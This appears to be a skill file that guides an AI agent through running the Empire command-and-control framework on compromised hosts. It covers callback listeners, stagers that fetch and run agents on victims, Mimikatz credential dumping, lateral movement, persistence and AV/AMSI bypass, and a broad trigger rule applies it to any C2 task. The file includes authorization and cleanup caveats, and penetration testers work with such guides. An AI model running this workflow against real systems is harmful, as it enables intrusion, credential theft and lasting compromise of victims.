---
name: empire
description: Use this skill whenever a task involves post-exploitation command-and-control (C2), establishing a beacon/agent on a compromised host, PowerShell or Python agents, setting up an HTTP/HTTPS/SMB listener, generating a stager/launcher (PowerShell one-liner, macro, HTA, DLL, bat), credential dumping (Mimikatz), lateral movement, privilege escalation, persistence, AMSI/AV bypass, or any use of Empire / PowerShell Empire / Starkiller. Trigger on phrases like "set up a C2", "get a beacon", "post-exploitation framework", "generate a PowerShell stager", "create an HTTP listener", "dump creds with Mimikatz", "move laterally", "establish persistence", or any mention of empire (powershell-empire) directly — even if the user doesn't name Empire explicitly but the task is C2 / agent management after initial access. Empire is a server+client framework, not a one-shot command.

---

# Empire

## What It Is

Empire (the actively maintained BC-Security fork, a.k.a. PowerShell Empire) is a post-exploitation **command-and-control** framework. A central **server** manages listeners and tasking; **agents** (PowerShell on Windows, Python on Linux/macOS) call back to a listener and are driven through a **client** (CLI or the Starkiller web UI). It handles staging, credential harvesting, lateral movement, privilege escalation, persistence, and AV/AMSI bypass.

**Check installed:** `powershell-empire --version` (or `empire --version`); confirm with `which powershell-empire empire`.
**No special privilege to run the framework itself** — but listeners bind local ports (low ports need root), and many *modules* require the **agent** to run with local-admin/SYSTEM on the victim.

---

## How It Works

1. **Start the server** — the C2 backend that holds listeners, agents, modules, and the database (`powershell-empire server` / `empire server`).
2. **Connect a client** — the operator interface (`powershell-empire client` / `empire client`, or the Starkiller GUI) talks to the server over its REST/socket API with credentials.
3. **Create a listener** — choose a transport (HTTP, HTTPS, SMB named pipe), set host/port, `execute`. This is what agents call back to.
4. **Generate a stager/launcher** — produce the payload that, when run on the target, downloads and runs the agent (PowerShell one-liner, macro, HTA, DLL, bat, etc.).
5. **Deliver the stager** — out of band (phishing, an existing shell, another tool). Empire does **not** deliver it for you.
6. **Agent check-in** — the stager runs, the agent beacons to the listener and appears in `agents`.
7. **Interact & task** — `interact <agent>`, run shell commands, `usemodule <module>` for Mimikatz, situational awareness, lateral movement, persistence, etc.

**Default behavior:** nothing runs until you create a listener and stage an agent. Empire is an interactive, long-lived service — not a scan-and-exit CLI.

---

## Agent Integration — Hannibal

- **Invoke:** two long-running processes — start the server, then drive the client. BC-Security Empire 5.x uses subcommands: `empire server` (or `powershell-empire server`) and `empire client` (or `powershell-empire client`) — no `--rest`/`--client` flags. Confirm the exact CLI on the box with `--help`.
- **Privileges:** the framework runs as a normal user; binding privileged ports and most post-ex *modules* depend on the agent's privilege on the victim, not on how you launched the server.
- **Long-running / stateful:** server and any agents persist across the session. This is C2 infrastructure, not a one-shot command — budget for setup, callback wait, and teardown.
- **Timeouts:** server boot ~10–60s (DB + plugins). Agent callback latency depends on the listener's configured **beacon interval/jitter** (`DefaultDelay`) — a beacon may take from seconds to minutes to appear; don't assume instant check-in.
- **Exit codes / readiness:** treat the server as a service — poll its API/port for readiness rather than relying on exit status. A non-zero early exit means port conflict, bad creds, or a broken install.
- **Nothing-found vs failure:** an empty `agents` list usually means the stager hasn't run or was blocked by AV/EDR/network — not an Empire failure. A listener that won't `execute` (port in use, bad cert) is a real error.
- **Cleanup (important):** kill agents (`kill <agent>`), remove any persistence you installed on victims, stop listeners, and shut the server down. Leaving C2 infrastructure or persistence behind is both noisy and a liability.
- **Chain output to:** stagers come *from* initial access (phishing macro, a shell from Metasploit, a deployed `.bat`); harvested creds → crackmapexec / impacket / hydra; recon from agent modules feeds lateral-movement decisions. Pair with Starkiller for a GUI view of the same server.

---

## Decision Tree — Pick Your Command

| Goal | Action |
|------|--------|
| Start the C2 backend | `powershell-empire server` (or `empire server`) |
| Connect the operator console | `powershell-empire client` (or `empire client`) |
| List/select a listener type | `uselistener http` → set options → `execute` |
| See running listeners | `listeners` |
| Build a payload to run on target | `usestager <stager>` → set Listener → `generate` |
| See active agents | `agents` |
| Drive a specific agent | `interact <agent_name>` |
| Run a post-ex module | `usemodule <module>` → set options → `execute` |
| Search modules | `searchmodule <keyword>` |
| Run a raw shell command on an agent | (inside `interact`) `shell <cmd>` |
| Kill an agent | `kill <agent>` |
| Use the web GUI instead | launch **Starkiller** against the same server |

---

## Listeners

The callback channels agents connect to. Select with `uselistener <type>`, set options, then `execute`.

| Listener | Notes |
|----------|-------|
| `http` | Plain HTTP beacon — most common, simplest to stand up |
| `http_com` | HTTP over COM object |
| `http_hop` | Redirector / "hop" listener (front your real C2) |
| `http_foreign` | Hand a session to another framework's listener |
| `https` (http + cert) | TLS — provide a certificate for encrypted beacons |
| `smb` / `port_forward_pivot` | SMB named-pipe / pivot listeners for internal segments |
| `onedrive` / `dbx` | Third-party (OneDrive/Dropbox) C2 channels |

Key listener options: `Name`, `Host` (callback URL), `Port`, `DefaultDelay` (beacon interval, seconds), `DefaultJitter`, `CertPath` (for HTTPS), `KillDate`, `WorkingHours`.

---

## Stagers

The initial payload that pulls down and launches the agent. Select with `usestager <stager>`, set the `Listener`, then `generate`.

| Stager | Output |
|--------|--------|
| `multi/launcher` | PowerShell one-liner launcher (most used) |
| `multi/bat` | Windows `.bat` wrapper |
| `multi/macro` | Office VBA macro |
| `windows/hta` | HTA file (mshta) |
| `windows/dll` | Reflective DLL |
| `windows/launcher_bat` / `windows/launcher_vbs` | bat / vbs launchers |
| `windows/macroless_msword` | Macroless Word delivery |
| `multi/launcher` (Python) | Python launcher for Linux/macOS agents |

> Stager names vary by Empire version and language; list options inside `usestager` or with `searchmodule`. Empire generates the payload only — **delivery is your job**.

---

## Modules (post-exploitation)

Run against an interacted agent via `usemodule <module>`. Broad categories:

| Category | Examples of what it covers |
|----------|----------------------------|
| Credentials | `credentials/mimikatz/*` (logonpasswords, dcsync), token theft |
| Privesc | `privesc/*` — bypassuac variants, getsystem, service abuse |
| Situational awareness | host/network/AD recon (`situational_awareness/network/*`) |
| Lateral movement | `lateral_movement/*` — invoke_psexec, invoke_wmi, invoke_smbexec |
| Persistence | `persistence/*` — registry, schtasks, WMI subscriptions |
| Collection | keylogging, screenshots, clipboard |
| Management | AMSI/script-block-logging bypass, process injection |

Use `searchmodule <keyword>` to find the exact module name, then `info` to see required options.

---

## Common Agent / Console Commands

| Command | Action |
|---------|--------|
| `listeners` | List configured listeners |
| `uselistener <type>` | Configure a new listener |
| `usestager <stager>` | Build a stager/launcher |
| `agents` | List checked-in agents |
| `interact <name>` | Drop into an agent's context |
| `rename <old> <new>` | Rename an agent |
| `shell <cmd>` | Run a shell command on the interacted agent |
| `usemodule <module>` | Load/run a post-ex module |
| `searchmodule <kw>` | Search modules by keyword |
| `info` | Show options for the selected listener/stager/module |
| `kill <agent>` | Terminate an agent |
| `back` / `main` | Step out of the current menu |

---

## Common Commands

```bash
# --- Start the framework (BC-Security Empire 5.x) ---
powershell-empire server                      # C2 backend
powershell-empire client                      # operator console (separate shell)

# --- Same thing under the shorter alias ---
empire server                                 # server
empire client                                 # client

# --- Inside the client (interactive menu, not shell) ---
# uselistener http
#   set Host http://10.10.10.5:8080
#   set Port 8080
#   set DefaultDelay 5
#   execute
# usestager multi/launcher
#   set Listener http
#   generate                 # copy the PowerShell one-liner to run on target
# agents                     # wait for callback
# interact <AGENTNAME>
#   shell whoami
#   usemodule credentials/mimikatz/logonpasswords
#   execute
# kill <AGENTNAME>           # cleanup when done
```

---

## Caveats

- **Authorization is mandatory.** Empire is offensive C2 — establishing agents, dumping credentials, moving laterally, and installing persistence are intrusive acts. Only run against systems you are explicitly, contractually authorized to test.
- **EDR/AV heavily detect Empire.** Default stagers, traffic patterns, and Mimikatz modules are well-signatured. Expect blocked stagers and killed agents unless you tailor listeners (HTTPS, malleable profiles, custom certs, jitter) and obfuscation.
- **Server + client, not one-shot.** It's long-running infrastructure; the agent must manage startup, callback waiting (governed by beacon delay/jitter), and clean shutdown.
- **Empire does not deliver payloads.** Stager delivery (phishing, an existing shell, another tool) is separate — Empire only generates the launcher.
- **Module privilege matters.** Many modules silently do nothing without local-admin/SYSTEM on the agent; check `info`/output rather than assuming success.
- **Clean up after yourself.** Remove persistence, kill agents and listeners, and stop the server. Orphaned C2 or persistence on a client network is a serious liability.
- **Use the maintained fork.** BC-Security Empire (PowerShell-Empire) is current and needs Python 3.x; the original is deprecated. Confirm exact subcommands/stager names with `--help` / in-console `help` on the installed build.
